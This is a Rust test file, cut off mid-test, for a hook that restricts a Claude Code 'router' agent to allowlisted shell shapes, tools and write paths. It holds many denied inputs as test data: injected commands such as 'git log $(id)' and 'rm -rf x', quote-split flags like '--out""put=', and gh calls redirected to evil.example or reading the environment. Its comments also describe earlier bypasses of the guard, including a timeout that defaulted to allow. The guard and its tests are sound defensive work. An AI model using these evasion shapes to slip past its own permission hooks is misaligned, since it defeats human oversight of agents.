//! The router guard `scripts/router-guard.jq` and the settings that wire it: the shapes it admits and refuses.
compiled!();

use super::*;

/// Blocker 1 of the close review: `--out""put=` (and kin) reached the shell as `--output=` because the
/// hook judged raw shell text by substring. Every documented shape still passes.
#[test]
fn router_bash_guard_judges_plain_words_so_shell_cannot_reassemble_a_denied_flag() {
    for denied in [
        r#"git log -1 --format=#!/bin/sh%n --out""put=scripts/router-worker.sh"#,
        "git log -1 --out''put=x",
        r"git log -1 --out\put=x",
        "git log -1 --out{put,}=x",
        "git log -1 --outp=x",
        "git show --output=x HEAD",
        "git log $(id)",
        "git log `id`",
        "git status; rm -rf x",
        "git log | sh",
        "git log > x",
        "git log\nrm x",
        "git log -- *.rs",
        "gh pr list -R evil.example/a/b",
        "gh pr list --repo=evil.example/a/b",
        // fix-round re-check: a -R inside a short-flag cluster, a PR URL, gh's jq over the environment
        "gh pr list -dR evil.example/a/b",
        "gh pr view -cRevil.example/a/b 1",
        "gh pr view https://evil.example/o/SECRET/pull/1",
        "gh pr list --json number -q env",
        "gh pr view 1 --web",
        "scripts/router-worker.sh spawn a ../x .router/briefs/a.md opus",
        "scripts/router-worker.sh wait ../x",
        "scripts/router-worker.sh wait n;id",
        "scripts/router-worker.sh wait $(id)",
        "rm -rf x",
        "claude -p hi",
        "kill 1",
        "git -c core.pager=sh log",
        "scripts/router-watch.sh pushed 1a2b3c4 main --upload-pack=x",
        "scripts/router-watch.sh commit -b x y",
        "scripts/router-watch.sh commit b 1a2b3c4 ../x",
        "X=1 scripts/router-watch.sh signed 1a2b3c4",
        "scripts/router-watch.sh watch main",
        "scripts/router-watch.sh signed",
        "scripts/router-watch.sh signed $(id)",
        // the watch word class: plain words only, never a dots-only path, a rev expression or a flag
        "scripts/router-watch.sh merged 1a2b3c4 main+x",
        "scripts/router-watch.sh commit a:b 1a2b3c4",
        "scripts/router-watch.sh signed HEAD^",
        "scripts/router-watch.sh signed HEAD~1",
        "scripts/router-watch.sh merged 1a2b3c4 main@{1}",
        r#"scripts/router-watch.sh signed "1a2b3c4""#,
        "scripts/router-watch.sh signed '1a2b3c4'",
        r"scripts/router-watch.sh signed 1a2b\3c4",
        "scripts/router-watch.sh signed  1a2b3c4",
        "scripts/router-watch.sh commit b 1a2b3c4 .",
        "scripts/router-watch.sh commit b 1a2b3c4 ..",
        "scripts/router-watch.sh commit b 1a2b3c4 ...",
        "scripts/router-watch.sh pushed 1a2b3c4 a--output",
        "scripts/router-watch.sh signed x=y",
    ] {
        assert!(bash(denied).is_some(), "guard allowed {denied:?}");
    }
    // DoS: an unbounded trim once ran past the hook's 10s timeout, which Claude Code treats as allow
    let t = Instant::now();
    assert!(bash(&format!("rm -rf x{}y", " ".repeat(100_000))).is_some());
    assert!(t.elapsed() < Duration::from_secs(3), "guard took {:?} on a long command", t.elapsed());
    assert!(bash("rm x").unwrap().contains("scripts/router-watch.sh commit|signed|merged|pushed|tagged"), "deny message omits the watch shape");
    assert!(bash("rm x").unwrap().contains("scripts/router-inbox.sh"), "deny message omits the inbox shape");
    assert!(bash("rm x").unwrap().contains("scripts/router-app.sh"), "deny message omits the update log's shapes");

    let mut allowed = vec![
        "git log --oneline -5".to_string(),
        "git diff HEAD~1 HEAD^ -- src/main.rs".into(),
        "git log -1 --notes=mr --format=%N 9787799dccec525966570861689ccb6e2c2fc615".into(),
        "git show HEAD:src/main.rs".into(),
        "gh pr view 12 --json title,state".into(),
        "gh pr list --state open -L 5 --author vuluu".into(),
        "gh pr status".into(),
        "scripts/router-worker.sh spawn e-x-w1 /Users/o/Keel-x .router/briefs/e-x-w1.md opus".into(),
        "scripts/router-worker.sh worktree add wu/E-X/w1-a".into(),
        "scripts/router-worker.sh stop e-x-w1".into(),
        "scripts/router-watch.sh commit wu/E-SEED2/w12-owner-watch fa5a25d16d953d5858c35b58e6025a6a7903ff8b skills/keel-router/SKILL.md .claude/skills/keel-router/SKILL.md".into(),
        "scripts/router-watch.sh signed fa5a25d16d953d5858c35b58e6025a6a7903ff8b".into(),
        "scripts/router-watch.sh merged fa5a25d epic/E-SEED2".into(),
        "scripts/router-watch.sh pushed fa5a25d main".into(),
        "scripts/router-watch.sh tagged v0.2.0 fa5a25d".into(),
        "scripts/router-watch.sh commit b fa5a25d .claude/x .a.b/c".into(),
    ];
    // permissions.allow serves workers and the router alike: every router entry is a shape the guard
    // accepts (one source of truth, no drift); every worker-only entry is one it refuses the router.
    // the launcher and `router-watch.sh` (E-SEED2.W12) are router entries; cargo/keel are
    // worker-only, and these shapes stay refused whether or not settings lists them.
    let mut worker_only: Vec<String> =
        ["cargo test", "cargo build", "keel notes write test", "keel preflight wu HEAD", "keel check"].map(String::from).to_vec();
    // The Edit lines (the router's Write targets) are held by settings_allow_exactly_the_guards_write_targets.
    for a in settings()["permissions"]["allow"].as_array().unwrap().iter().filter(|a| a.as_str().unwrap().starts_with("Bash(")) {
        let a = a.as_str().unwrap().strip_prefix("Bash(").unwrap().strip_suffix(')').unwrap();
        let cmd = match a.strip_suffix(" *") {
            Some(p) if p.ends_with(" stop") || p.ends_with(" resume") || p.ends_with(" status") || p.ends_with(" watchdog start") => format!("{p} n"),
            Some(p) if p.ends_with(" worktree add") || p.ends_with(" worktree remove") => format!("{p} wu/E-X/w1-a"),
            Some(p) if p.ends_with("router-watch.sh") => format!("{p} signed 1a2b3c4"),
            // E-WSANDBOX.W7 G1: one line per kind
            Some(p) if p.contains("router-watch.sh ") => format!("{p} 1a2b3c4"),
            Some(p) if p.ends_with("router-inbox.sh watch") => format!("{p} 6600"),
            Some(p) if p.ends_with("router-inbox.sh consume") => format!("{p} 1794659383-abc123"),
            Some(p) if p.ends_with("router-app.sh start") => format!("{p} keel-1c"),
            Some(p) if p.ends_with("router-app.sh stage") => format!("{p} E-APPLIST.W1 plan-to-read 1a2b3c4"),
            Some(p) if p.ends_with("router-app.sh del") => format!("{p} question/q1"),
            // E-APPLIVE.W1: an item's draft published or taken down, the catching-up mark
            Some(p) if p.ends_with("router-app.sh item put") || p.ends_with("router-app.sh item del") || p.ends_with("router-app.sh item note") => {
                format!("{p} a-1")
            }
            // E-APPHIST.W1: a worker tied to an item
            Some(p) if p.ends_with("router-app.sh item worker") => format!("{p} a-1 w-1"),
            // E-ROUTERMERGE: merge, sync and push after the owner's sign-off
            Some(p) if p.ends_with("router-worker.sh merge") => format!("{p} wu/E-X/w1-a 0123456789abcdef0123456789abcdef01234567"),
            Some(p) if p.ends_with("router-worker.sh sync") => format!("{p} epic/E-X"),
            Some(p) if p.ends_with("router-worker.sh push") => format!("{p} main"),
            // E-SANDTRIM.W2: a worker's refused command read, approved and revoked
            Some(p) if p.ends_with("router-worker.sh request") || p.ends_with("router-worker.sh revoke") => format!("{p} n 1"),
            Some(p) if p.ends_with("router-worker.sh approve") => {
                format!("{p} n 1 0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef --minutes 120")
            }
            Some(p) if p.starts_with("scripts/") => format!("{p} n /w .router/briefs/n.md opus"),
            Some(p) => format!("{p} HEAD"),
            None => a.to_string(),
        };
        if ["cargo ", "keel "].iter().any(|w| a.starts_with(w)) {
            worker_only.push(cmd);
        } else {
            allowed.push(cmd);
        }
    }
    for ok in &allowed {
        assert_eq!(bash(ok), None, "guard denied documented shape {ok:?}");
    }
    for w in &worker_only {
        assert!(bash(w).is_some(), "guard allowed worker-only {w:?} to the router");
    }
}

/// E-RGUARD.W2: the router may run the owner sender as one plain shape per mode, and write the
/// body file it reads; a quoted body or any other notify path is not a shape the guard allows.
#[test]
fn router_guard_allows_the_owner_sender_only_as_a_plain_shape() {
    for ok in ["scripts/notify-owner.py --check", "scripts/notify-owner.py --send", "scripts/notify-owner.py --dry-run"] {
        assert_eq!(bash(ok), None, "guard denied {ok:?}");
    }
    for bad in [
        "scripts/notify-owner.py --send hello",
        "scripts/notify-owner.py --send 'hello; rm -rf x'",
        "scripts/notify-owner.py --check extra",
        "scripts/notify-owner.py",
    ] {
        assert!(bash(bad).is_some(), "guard allowed {bad:?}");
    }
    let write = |p: &str| guard("router", "Write", serde_json::json!({ "file_path": p }));
    assert_eq!(write("/r/.router/notify/owner.md"), None, "the owner body must be writable");
    assert!(write("/r/.router/notify/other.md").is_some(), "only owner.md is the notify body");
    assert!(write("/r/.router/briefs/x.txt").is_some(), "a brief is a .md file");
}

/// E-RGUARD epic review round 1: the owner body's path is held twice, as the sender's
/// `DEFAULT_BODY` and as the guard's Write rule. Both are read from their files here: the guard
/// admits a router Write to exactly the path the sender reads from its working directory. The
/// import runs with bytecode off (`-B`, PYTHONDONTWRITEBYTECODE), so no `scripts/__pycache__`
/// lands in the checkout.
#[test]
fn the_guard_admits_the_body_path_the_owner_sender_reads() {
    let load = "import importlib.util, sys\n\
                spec = importlib.util.spec_from_file_location('notify_owner', sys.argv[1])\n\
                module = importlib.util.module_from_spec(spec)\n\
                spec.loader.exec_module(module)\n\
                print(module.DEFAULT_BODY.as_posix())";
    let cache = root().join("scripts/__pycache__");
    let cached_before = cache.exists();
    let o =
        common::cmd("python3").arg("-B").env("PYTHONDONTWRITEBYTECODE", "1").arg("-c").arg(load).arg(root().join("scripts/notify-owner.py")).output().unwrap();
    assert!(cached_before || !cache.exists(), "reading DEFAULT_BODY wrote {} into the checkout", cache.display());
    assert!(o.status.success(), "could not read DEFAULT_BODY: {}", String::from_utf8_lossy(&o.stderr));
    let body = String::from_utf8(o.stdout).unwrap().trim().to_string();
    assert!(!body.is_empty() && !body.starts_with('/'), "the sender's body is not a checkout-relative path: {body:?}");
    let write = |p: &str| guard("router", "Write", serde_json::json!({ "file_path": format!("/r/{p}") }));
    assert_eq!(write(&body), None, "the guard refuses the router's Write to the body the sender reads: {body}");
    assert!(write(&format!("{body}.bak")).is_some(), "the guard admits a path beside the sender's body");
}

/// Review of 67b0de5: the guard must split gh's argv the way gh's flag parser (pflag) does. A
/// single-dash long name is a short flag plus an attached value to gh (`-label` = `-l abel`), so
/// the "value" after it becomes a flag of its own (`-label -R evil` really contacted evil.invalid);
/// a value starting with `-` is the same hole from the other side. Lists every leak, not the first.
#[test]
fn router_bash_guard_reads_gh_flags_as_gh_does() {
    let denied = [
        "gh pr list -label -R evil.example/a/b",
        "gh pr list -limit -R x/a/b",
        "gh pr list -author -R x/a/b",
        "gh pr list -label -q env --json number",
        "gh pr list -l -R x/a/b",
        "gh pr list -label --repo x/a/b",
        "gh pr list -author -w",
        // -s is --state to gh: only its enum check stops these today
        "gh pr list -state -R x/a/b",
        "gh pr list -search -R x/a/b",
        // gh has no -b/-h short today; one added later would make these live
        "gh pr list -base -R x/a/b",
        "gh pr list -head -R x/a/b",
        "gh pr view 1 -json -R x/a/b",
        // a value that is itself flag-shaped, and a short letter spelled as a long name
        "gh pr list --label -q env",
        "gh pr list --json=-R x/a/b",
        "gh pr list -L=-R x/a/b",
        "gh pr list --L 5",
    ];
    let leaks: Vec<_> = denied.iter().filter(|c| bash(c).is_none()).collect();
    assert!(leaks.is_empty(), "guard allowed {leaks:#?}");

    for ok in [
        "gh pr view 12 --json title,state",
        "gh pr list --state open -L 5 --author vuluu",
        "gh pr list -L=5 -s=open",
        "gh pr status",
        "gh pr status --json=a,b",
        "gh pr list -l bug -A vuluu -B main -H wu/x -S fix --label x --limit 3 --base main --head x --search y",
    ] {
        assert_eq!(bash(ok), None, "guard denied documented shape {ok:?}");
    }
}

/// Blocker 2 of the close review: `Agent`-tool subagents report their own agent_type, so the router
/// guard never sees them; the router may not start one, nor use any tool its agent file omits.
#[test]
fn router_guard_confines_the_router_to_its_tools_and_leaves_other_agents_alone() {
    for t in ["Agent", "Task", "Edit", "MultiEdit", "NotebookEdit", "Monitor", "mcp__x__y"] {
        assert!(guard("router", t, serde_json::json!({})).is_some(), "router may use {t}");
    }
    assert!(guard("router", "Skill", serde_json::json!({"skill": "code-review"})).is_some());
    assert_eq!(guard("router", "Skill", serde_json::json!({"skill": "keel-router"})), None);
    assert_eq!(guard("router", "Read", serde_json::json!({"file_path": "/etc/hosts"})), None);
    assert_eq!(guard("router", "Write", serde_json::json!({"file_path": "/r/.router/briefs/w1.md"})), None);
    for p in ["/r/.router/briefs/../x.md", "/r/scripts/router-worker.sh", "/r/.router/briefs/sub/x.md", "/r/.router/briefs/.x.md"] {
        assert!(guard("router", "Write", serde_json::json!({ "file_path": p })).is_some(), "router may Write {p}");
    }
    for a in ["worker", "general-purpose"] {
        assert_eq!(guard(a, "Bash", serde_json::json!({"command": "rm -rf x; claude -p hi"})), None);
        assert_eq!(guard(a, "Agent", serde_json::json!({})), None);
    }

    // the guard's tool list is exactly router.md's tools: line
    let agent = std::fs::read_to_string(root().join(".claude/agents/router.md")).unwrap();
    let mut md: Vec<&str> = agent.lines().find_map(|l| l.strip_prefix("tools:")).unwrap().split(',').map(str::trim).collect();
    let jq = std::fs::read_to_string(root().join("scripts/router-guard.jq")).unwrap();
    let def = jq.lines().find_map(|l| l.strip_prefix("def tools: [")).unwrap();
    let mut g: Vec<&str> = def.split(']').next().unwrap().split(',').map(|s| s.trim().trim_matches('"')).collect();
    md.sort();
    g.sort();
    assert_eq!(md, g, "router.md tools: and the guard's tools differ");
    assert!(!md.contains(&"Agent"), "router.md grants Agent");
}

/// Router SendMessage PreToolUse events as Claude Code 2.1.288 delivered them (E-ROUTER3.W1 capture;
/// ids and paths replaced). The harness adds type, recipient and content to what the router wrote,
/// which the old closed key set denied (backlog e-router-v2 R8).
const CAPTURED_SEND_MESSAGE: [&str; 2] = [
    r#"{"session_id":"s","transcript_path":"/t.jsonl","cwd":"/r","scratchpad_dir":"/t","prompt_id":"p","permission_mode":"default","agent_type":"router","hook_event_name":"PreToolUse","tool_name":"SendMessage","tool_input":{"to":"e-x-w1","message":"","notify_when_idle":true,"type":"message","recipient":"e-x-w1","content":""},"tool_use_id":"u1"}"#,
    r#"{"session_id":"s","transcript_path":"/t.jsonl","cwd":"/r","scratchpad_dir":"/t","prompt_id":"p","permission_mode":"default","agent_type":"router","hook_event_name":"PreToolUse","tool_name":"SendMessage","tool_input":{"to":"e-x-w1","summary":"ping","message":"ping: reply with pong","type":"message","recipient":"e-x-w1","content":"ping: reply with pong"},"tool_use_id":"u2"}"#,
];

/// E-ROUTER3.W1 (DEC-42): the router may message any named worker, an idle subscription or content
/// that steers it; the guard judges only the addressee, so harness-added keys never deny a call.
#[test]
fn router_guard_allows_send_message_to_a_named_worker_as_the_harness_sends_it() {
    for e in CAPTURED_SEND_MESSAGE {
        assert_eq!(guard_event(serde_json::from_str(e).unwrap()), None, "guard denied the captured {e}");
    }
    let send = |i: serde_json::Value| guard("router", "SendMessage", i);
    for ok in [
        serde_json::json!({"to": "e-x-w1", "notify_when_idle": true}),
        serde_json::json!({"to": "e-x-w1 [3fa9c1]", "message": "answer: keep the old flag", "summary": "answer"}),
        serde_json::json!({"to": "e-x-w1", "message": {"type": "shutdown_request"}}),
    ] {
        assert_eq!(send(ok.clone()), None, "guard denied {ok}");
    }
    for denied in [
        serde_json::json!({"message": "hi"}),
        serde_json::json!({"to": "", "message": "hi"}),
        serde_json::json!({"to": ["e-x-w1"], "message": "hi"}),
        serde_json::json!({"to": null, "notify_when_idle": true}),
        serde_json::json!("e-x-w1"),
        serde_json::json!(null),
    ] {
        assert!(send(denied.clone()).unwrap().contains("non-empty string"), "guard allowed {denied}");
    }
    assert_eq!(guard("router", "ListAgents", serde_json::json!({})), None);
    assert_eq!(guard("worker", "SendMessage", serde_json::json!({})), None);
}

/// E-RGUARD.W3: the router arms the report channel and acks with it; it never posts. The body is
/// free text, so `post` is the one verb no plain-word guard can admit.
#[test]
fn router_guard_admits_the_inbox_watcher_and_consume_but_never_post() {
    for ok in [
        "scripts/router-inbox.sh init",
        "scripts/router-inbox.sh status",
        "scripts/router-inbox.sh watch 6600",
        "scripts/router-inbox.sh watch 0",
        "scripts/router-inbox.sh consume 1794659383-abc123",
        "scripts/router-inbox.sh consume 1a.b_c-D",
    ] {
        assert_eq!(bash(ok), None, "guard denied documented shape {ok:?}");
    }
    let settings = settings();
    let allow: Vec<&str> = settings["permissions"]["allow"].as_array().unwrap().iter().map(|v| v.as_str().unwrap()).collect();
    assert!(!allow.contains(&"Bash(scripts/router-inbox.sh *)"), "settings still admit every inbox verb: {allow:?}");
    assert!(
        allow.contains(&"Bash(scripts/router-inbox.sh watch *)") && allow.contains(&"Bash(scripts/router-inbox.sh consume *)"),
        "the router's two shapes are not allowlisted: {allow:?}"
    );
    for denied in [
        "scripts/router-inbox.sh",
        "scripts/router-inbox.sh post",
        "scripts/router-inbox.sh post e-rguard-w3 REPORT hi",
        "scripts/router-inbox.sh watch",
        "scripts/router-inbox.sh watch -1",
        "scripts/router-inbox.sh watch 1x",
        "scripts/router-inbox.sh watch 6600 extra",
        "scripts/router-inbox.sh consume",
        "scripts/router-inbox.sh consume ../x",
        "scripts/router-inbox.sh consume x/y",
        "scripts/router-inbox.sh consume 1794659383-abc extra",
        "scripts/router-inbox.sh init extra",
        "scripts/router-inbox.sh status extra",
        "scripts/router-inbox.sh rm x",
        "scripts/router-inbox.sh watch 6600; id",
        r#"scripts/router-inbox.sh watch "6600""#,
        "X=1 scripts/router-inbox.sh watch 6600",
    ] {
        assert!(bash(denied).is_some(), "guard allowed {denied:?}");
    }
}

/// E-APPLIST.W1 (K14): the router writes its update log in plain words only - start with its name, a
/// work unit's stage, and the del of a question or a stage. `set` and `alert` carry free JSON, which no
/// plain-word guard can admit (the inbox's post precedent): they are for programs called without a shell.
#[test]
fn router_guard_admits_the_update_log_in_plain_words_only() {
    for ok in [
        "scripts/router-app.sh start keel-1c",
        "scripts/router-app.sh start a",
        "scripts/router-app.sh stage E-APPLIST.W1 plan-in-work",
        "scripts/router-app.sh stage E-APPLIST.W1 plan-to-read 1a2b3c4",
        "scripts/router-app.sh stage E-X.W12 plan-approved",
        "scripts/router-app.sh stage E-X.W1 building fa5a25d16d953d5858c35b58e6025a6a7903ff8b",
        "scripts/router-app.sh stage E-X.W1 in-review",
        "scripts/router-app.sh del question/q-1",
        "scripts/router-app.sh del wu/E-X.W1/stage",
    ] {
        assert_eq!(bash(ok), None, "guard denied documented shape {ok:?}");
    }
    for denied in [
        "scripts/router-app.sh",
        "scripts/router-app.sh start",
        "scripts/router-app.sh start keel-1c extra",
        "scripts/router-app.sh set worker/w1 1",
        "scripts/router-app.sh set router keel-1c",
        r#"scripts/router-app.sh set question/q1 "x""#,
        r#"scripts/router-app.sh alert {"headline":"h"}"#,
        "scripts/router-app.sh alert x",
        "scripts/router-app.sh del router",
        "scripts/router-app.sh del facts",
        "scripts/router-app.sh del worker/w1",
        "scripts/router-app.sh del worker/w1/report",
        "scripts/router-app.sh del epic/E-X/paused",
        "scripts/router-app.sh del wu/E-X.W1/conflict",
        "scripts/router-app.sh del question/q1 extra",
        "scripts/router-app.sh stage E-X.W1",
        "scripts/router-app.sh stage E-X.W1 done",
        "scripts/router-app.sh stage E-X.W1 building 1a2b3c4 extra",
        "scripts/router-app.sh stage E-X.W1 building HEAD",
        "scripts/router-app.sh stage E-X.W1 building HEAD~1",
        "scripts/router-app.sh start 'keel-1c'",
        r#"scripts/router-app.sh start "keel-1c""#,
        "scripts/router-app.sh start $USER",
        "scripts/router-app.sh start keel-1c > x",
        "scripts/router-app.sh start keel-1c; id",
        "scripts/router-app.sh start keel-1c && id",
        "X=1 scripts/router-app.sh start keel-1c",
        "scripts/../scripts/router-app.sh start keel-1c",
        "scripts/router-app.sh del question/../x",
        "scripts/router-app.sh wipe",
        "sh scripts/router-app.sh start keel-1c",
        "./scripts/router-app.sh start keel-1c",
    ] {
        assert!(bash(denied).is_some(), "guard allowed {denied:?}");
    }
    assert!(
        bash("scripts/router-app.sh set worker/w1 1")
            .unwrap()
            .contains("router-app.sh start <name>|stage <wu> <stage> [<tip>]|del question/<id>|del wu/<wu>/stage"),
        "the deny message does not name the update log's shapes"
    );
    assert!(
        bash("scripts/router-app.sh item get a")
            .unwrap()
            .contains("|item put|del|note <code>|item worker <code> <worker-name>|show items|sync begin|end|inbox wait (the store's script; item note reads the draft .router/app/notes/<code>.json, show items reads the items, inbox wait is the watch on the owner's inbox outside app mode)"),
        "the deny message does not name the item, note, worker, show, sync and inbox shapes"
    );
}

/// E-APPLIVE.W1 review L3: the guard admits the draft at <cwd>/.router/app/items/, and the script reads
/// <main checkout>/.router/app/items/: the two meet because the router runs in the main checkout
/// (project-router's "Router checkout" row), which the script finds from git.
#[test]
fn the_guards_draft_path_is_the_folder_the_script_reads_from_the_main_checkout() {
    let script = std::fs::read_to_string(root().join("scripts/router-app.sh")).unwrap();
    for line in
        ["ROOT=$(dirname \"$common\")", "APP=$ROOT/.router/app", "DRAFTS=$APP/$1", "DRAFT=$DRAFTS/$id.json", "open_draft items 8192", "open_draft notes 2048"]
    {
        assert!(script.lines().any(|l| l.trim() == line), "router-app.sh no longer has {line:?}");
    }
    assert_eq!(guard("router", "Write", serde_json::json!({"file_path": "/r/.router/app/items/a.json"})), None);
    assert_eq!(guard("router", "Write", serde_json::json!({"file_path": "/r/.router/app/notes/a.json"})), None);
    let rules = std::fs::read_to_string(root().join(".claude/skills/project-router/SKILL.md")).unwrap();
    assert!(
        rules.contains("The router itself runs as the owner's interactive session in the main checkout"),
        "project-router no longer puts the router in the main checkout"
    );
}

/// E-APPLIVE.W1: the router publishes an item in plain words - item put|del <id> and sync begin|end -
/// and writes its draft only at <checkout>/.router/app/items/<id>.json; every near miss is denied. E-APPHIST.W1 adds
/// item note <code>, item worker <code> <worker-name> and show items, and the note draft at
/// <checkout>/.router/app/notes/<code>.json; the store itself is never the router's to write or to open.
#[test]
fn router_guard_admits_item_drafts_and_the_item_and_sync_words_only() {
    for ok in [
        "scripts/router-app.sh item put a",
        "scripts/router-app.sh item put e-applive-w1-plan",
        "scripts/router-app.sh item del q-1",
        "scripts/router-app.sh sync begin",
        "scripts/router-app.sh sync end",
        "scripts/router-app.sh item note a",
        "scripts/router-app.sh item note e-apphist-w1",
        &format!("scripts/router-app.sh item note {}", "a".repeat(41)),
        "scripts/router-app.sh item worker a w1",
        "scripts/router-app.sh item worker e-apphist-w1 e-apphist-w1-build",
        &format!("scripts/router-app.sh item worker {} {}", "a".repeat(41), "b".repeat(41)),
        "scripts/router-app.sh show items",
    ] {
        assert_eq!(bash(ok), None, "guard denied {ok:?}");
    }
    for denied in [
        "scripts/router-app.sh item",
        "scripts/router-app.sh item put",
        "scripts/router-app.sh item put a b",
        "scripts/router-app.sh item get a",
        "scripts/router-app.sh item put A",
        "scripts/router-app.sh item put -a",
        "scripts/router-app.sh item put a.json",
        "scripts/router-app.sh item put ../a",
        "scripts/router-app.sh item put 'a'",
        "scripts/router-app.sh item put a; id",
        "scripts/router-app.sh item put a > x",
        "scripts/router-app.sh item put $X",
        "scripts/router-app.sh sync",
        "scripts/router-app.sh sync start",
        "scripts/router-app.sh sync end now",
        "scripts/router-app.sh sync END",
        &format!("scripts/router-app.sh item put {}", "a".repeat(42)),
        // item note: a code, nothing else; the text is a draft's, never an argument
        "scripts/router-app.sh item note",
        "scripts/router-app.sh item note a b",
        "scripts/router-app.sh item note A",
        "scripts/router-app.sh item note -a",
        "scripts/router-app.sh item note a.json",
        "scripts/router-app.sh item note ../a",
        "scripts/router-app.sh item note a; id",
        "scripts/router-app.sh item note a > x",
        "scripts/router-app.sh item note $X",
        &format!("scripts/router-app.sh item note {}", "a".repeat(42)),
        // item worker: a code and a worker name, in plain words
        "scripts/router-app.sh item worker",
        "scripts/router-app.sh item worker a",
        "scripts/router-app.sh item worker a b c",
        "scripts/router-app.sh item worker A b",
        "scripts/router-app.sh item worker a B",
        "scripts/router-app.sh item worker a -b",
        "scripts/router-app.sh item worker a b; id",
        "scripts/router-app.sh item worker a $X",
        "scripts/router-app.sh item worker a ../b",
        &format!("scripts/router-app.sh item worker {} b", "a".repeat(42)),
        &format!("scripts/router-app.sh item worker a {}", "b".repeat(42)),
        // show items: bare
        "scripts/router-app.sh show",
        "scripts/router-app.sh show item",
        "scripts/router-app.sh show items extra",
        "scripts/router-app.sh show items > x",
        "scripts/router-app.sh show items; id",
        "scripts/router-app.sh show Items",
        // note <code> <by> <text> carries free text: only the watchdog's fixed argv runs it
        "scripts/router-app.sh note e-x watchdog text",
        "scripts/router-app.sh note e-x watchdog",
        "scripts/router-app.sh note e-x worker:w1 text",
        "scripts/router-app.sh note",
    ] {
        assert!(bash(denied).is_some(), "guard allowed {denied:?}");
    }
    let write = |p: &str| guard("router", "Write", serde_json::json!({ "file_path": p }));
    for ok in [
        "/r/.router/app/items/a.json",
        "/r/.router/app/items/e-applive-w1-plan.json",
        &format!("/r/.router/app/items/{}.json", "a".repeat(41)),
        "/r/.router/app/notes/a.json",
        "/r/.router/app/notes/e-apphist-w1.json",
        &format!("/r/.router/app/notes/{}.json", "a".repeat(41)),
        // E-APPRUN.W2 rule 9: the data a command reads, one flat folder
        "/r/.router/data/fix.patch",
        "/r/.router/data/a",
        "/r/.router/data/a.b-c_d",
        "/r/.router/data/_x",
        &format!("/r/.router/data/{}", "a".repeat(64)),
    ] {
        assert_eq!(write(ok), None, "the guard refuses the draft {ok}");
    }
    for p in [
        "/r/.router/data/",
        "/r/.router/data/.hidden",
        "/r/.router/data/a/b",
        "/r/.router/data//a",
        "/r/.router/data/../x",
        "/r/.router/database/x",
        "/r/x/.router/data/a",
        "/other/.router/data/a",
        &format!("/r/.router/data/{}", "a".repeat(65)),
    ] {
        assert!(write(p).is_some(), "router may Write {p:?}");
    }
    for p in [
        "/r/.router/app/state.json",
        "/r/.router/app/log.jsonl",
        "/r/.router/app/store.db",
        "/r/.router/app/store.db-journal",
        "/r/.router/app/store.db-wal",
        "/r/.router/app/store.db-shm",
        "/r/.router/app/notes/.x.json",
        "/r/.router/app/notes/A.json",
        "/r/.router/app/notes/-a.json",
        "/r/.router/app/notes/a.json.tmp",
        "/r/.router/app/notes/a/b.json",
        "/r/.router/app/notes/../store.db",
        "/r/.router/app/notes/a.json\n",
        "/r/.router/app/notes/",
        "/other/.router/app/notes/a.json",
        "/r/x/.router/app/notes/a.json",
        &format!("/r/.router/app/notes/{}.json", "a".repeat(42)),
        "/r/.router/app/items/.x.json",
        "/r/.router/app/items/A.json",
        "/r/.router/app/items/-a.json",
        "/r/.router/app/items/a.json.tmp",
        "/r/.router/app/items/a.JSON",
        "/r/.router/app/items/a/b.json",
        "/r/.router/app/items/../state.json",
        "/r/.router/app/items/a.json\n",
        "/r/.router/app/items/",
        "/other/.router/app/items/a.json",
        "/r/x/.router/app/items/a.json",
        &format!("/r/.router/app/items/{}.json", "a".repeat(42)),
    ] {
        assert!(write(p).is_some(), "router may Write {p:?}");
    }
    let why = write("/r/.router/app/state.json").unwrap();
    for piece in [
        "item drafts <checkout>/.router/app/items/<code>.json",
        "note drafts <checkout>/.router/app/notes/<code>.json",
        "command data <checkout>/.router/data/<name>",
    ] {
        assert!(why.contains(piece), "the Write deny message omits {piece:?}: {why}");
    }
}

/// E-APPHIST.W1: sqlite3 stays outside the whitelist in any shape - the router reads the store only through
/// `show items` and writes it only through the script - and Edit and Write of the store or of anything beside it are
/// denied, as are the other tools that could reach it (Read stays: its path is no write).
#[test]
fn sqlite3_is_outside_the_whitelist_in_any_shape_and_the_store_is_never_written() {
    for denied in [
        "sqlite3",
        "sqlite3 .router/app/store.db",
        "sqlite3 .router/app/store.db .dump",
        "sqlite3 -readonly .router/app/store.db select",
        "sqlite3 -json .router/app/store.db",
        "sqlite3 -safe -readonly /r/.router/app/store.db",
        "sqlite3 :memory:",
        "scripts/sqlite3 x",
        "/usr/bin/sqlite3 .router/app/store.db",
        "env sqlite3 .router/app/store.db",
        "scripts/router-app.sh sqlite3",
        "scripts/router-app.sh sqlite3 .router/app/store.db",
        "scripts/router-app.sh show items | sqlite3 x",
        "git status; sqlite3 x",
        "cat .router/app/store.db",
        "rm .router/app/store.db",
        "mv .router/app/store.db x",
    ] {
        assert!(bash(denied).is_some(), "guard allowed {denied:?}");
    }
    for p in [".router/app/store.db", ".router/app/store.db-journal", ".router/app/store.db-wal", ".router/app/store.db-shm", ".router/app/.lock"] {
        for tool in ["Write", "Edit", "NotebookEdit"] {
            assert!(guard("router", tool, serde_json::json!({"file_path": format!("/r/{p}")})).is_some(), "{tool} of {p} was admitted");
        }
    }
}

/// E-APPLIST.W1: the guard and `scripts/router-app.sh` each hold the router's words, so every probe of
/// the router's three shapes gets the same verdict from both, as the inbox pair does: the router is
/// never denied a word the script takes, and never admitted to one the script refuses.
#[test]
fn the_guard_and_the_app_script_take_the_same_words() {
    let d = TempDir::new().unwrap();
    let main = d.path().join("main");
    std::fs::create_dir_all(main.join("scripts")).unwrap();
    std::fs::copy(root().join("scripts/router-app.sh"), main.join("scripts/router-app.sh")).unwrap();
    common::git_shim(&d.path().join("shim"));
    let path = common::path_with(d.path().join("shim"));
    assert!(common::cmd("git").args(["init", "-q"]).current_dir(&main).output().unwrap().status.success());
    let script = |words: &str| {
        let o = common::cmd("sh").arg(main.join("scripts/router-app.sh")).args(words.split(' ')).env("PATH", &path).output().unwrap();
        let out = format!("{}{}", String::from_utf8_lossy(&o.stdout), String::from_utf8_lossy(&o.stderr));
        match o.status.code() {
            Some(0) => true,
            Some(2) => false,
            c => panic!("{words:?}: exit {c:?}: {out}"),
        }
    };
    assert!(script("start keel-1c"), "the script refuses its own start");
    let long = |n: usize| "a".repeat(n);
    let mut probes: Vec<String> = Vec::new();
    for name in ["keel-1c", "a", "0", "a-", "-a", "A", "a_b", "a.b", "a:b", &long(32), &long(33)] {
        probes.push(format!("start {name}"));
    }
    for wu in [
        "E-X.W1",
        "E-APPLIST.W1",
        "E-A1B2.W999",
